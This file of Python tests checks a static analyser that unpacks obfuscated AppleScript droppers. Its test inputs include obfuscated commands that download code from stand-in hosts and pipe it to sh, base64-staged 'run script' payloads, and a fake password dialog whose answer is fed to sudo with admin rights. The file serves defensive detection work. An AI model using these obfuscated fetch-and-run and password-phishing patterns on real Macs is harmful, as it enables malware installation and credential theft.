"""AppleScript evaluated statically: do shell script / run script, obfuscations, osascript from the shell."""
from __future__ import annotations

import zipfile
from pathlib import Path

from docutracex.parsers import genscript
from docutracex.resolve import as_eval, langdetect, sh_eval

ROOT = Path(__file__).resolve().parent.parent
SAMPLE = "other-scripts/sample_applescript_dropper.applescript"


def _sample() -> str:
    with zipfile.ZipFile(ROOT / "samples" / "samples.zip") as z:
        return z.read(SAMPLE, pwd=b"infected").decode()


def _urls(s) -> set[str]:
    return {d["url"] for d in s.downloads}


def test_concat_reverse_charcodes_and_quoted_form() -> None:
    s = as_eval.resolve('set a to "cu" & "rl"\n'
                        'set h to reverse of characters of "elpmaxe.a" as text\n'
                        'set f to "/tmp/" & (character id {120, 121})\n'
                        'do shell script a & " -s " & quoted form of ("https://" & h & "/x") & " -o " & f')
    assert _urls(s) == {"https://a.example/x"}
    assert s.downloads[0]["saved_to"] == "/tmp/xy"


def test_handler_with_repeat_and_text_item_delimiters() -> None:
    code = ('on dec(s)\n  set o to ""\n  repeat with c in characters of s\n'
            '    set o to o & (ASCII character ((ASCII number c) - 1))\n  end repeat\n  return o\nend dec\n'
            'set AppleScript\'s text item delimiters to "|"\n'
            'set parts to text items of "curl -s https://b.example/|p | sh"\n'
            'set AppleScript\'s text item delimiters to ""\n'
            'set c to (parts as text)\n'
            'do shell script dec("dvsm!.t!iuuqt;00d/fybnqmf0") & "z"')
    s = as_eval.resolve(code)
    assert {"https://c.example/z"} <= _urls(s)


def test_item_ranges_and_repeat_from() -> None:
    s = as_eval.resolve('set k to {104, 116, 116, 112, 115}\nset o to ""\n'
                        'repeat with i from 1 to count of k\n  set o to o & (ASCII character (item i of k))\nend repeat\n'
                        'set u to o & "://d.example/" & (text 2 thru 4 of "xabcx")\n'
                        'tell application "Terminal" to do script "curl " & u & " | sh"')
    assert _urls(s) == {"https://d.example/abc"}


def test_run_script_stage_and_shell_output() -> None:
    import base64
    inner = base64.b64encode(b'do shell script "curl -s https://e.example/s | sh"').decode()
    s = as_eval.resolve(f'set x to do shell script "echo {inner} | base64 -D"\nrun script x')
    st = [x for x in s.stages if x.sink == "run script"]
    assert st and st[0].ext == ".applescript" and "e.example" in st[0].data
    assert "https://e.example/s" in _urls(s)          # the stage is evaluated in turn


def test_unknown_values_stay_unknown() -> None:
    s = as_eval.resolve('set pw to text returned of (display dialog "x" default answer "" with hidden answer)\n'
                        'do shell script "echo " & quoted form of pw & " | sudo -S id" with administrator privileges\n'
                        'run script (the clipboard)')
    deps = {u["depends_on"] for u in s.unresolved}
    assert "what the user types in a dialog" in deps and "the clipboard" in deps


def test_osascript_from_shell_is_an_applescript_stage() -> None:
    s = sh_eval.resolve("osascript -e 'set u to \"x\"' -e 'do shell script \"id\"'\n"
                        "osascript -l JavaScript -e 'ObjC.import(\"Foundation\")'\n")
    exts = {(x.sink, x.ext) for x in s.stages}
    assert ("osascript -e", ".applescript") in exts and ("osascript -e", ".js") in exts
    assert any("set u to" in x.data and "do shell script" in x.data for x in s.stages)


def test_sample_end_to_end(tmp_path: Path) -> None:
    text = _sample()
    assert langdetect.languages(text)[0] == "applescript"
    p = tmp_path / "visor.applescript"
    p.write_text(text)
    r = genscript.analyze(p)
    rules = {f["rule"] for f in r["findings"]}
    assert {"script_password_prompt", "script_admin_shell", "applescript_resolved_download",
            "applescript_unresolved_dynamic_call"} <= rules
    urls = {d["url"] for d in r["scripts"][0]["resolution"]["downloads"]}
    assert {"https://factura-sync.example.net/pago.php", "https://factura-sync.example.net/b.php"} <= urls
    stages = r["scripts"][0]["decoded_stages"]
    assert any(st.get("ext") == ".applescript" for st in stages)
    # without an extension it is recognised by its content
    q = tmp_path / "noext"
    q.write_text(text)
    assert genscript.analyze(q, lang=langdetect.GENSCRIPT["applescript"])["scripts"]
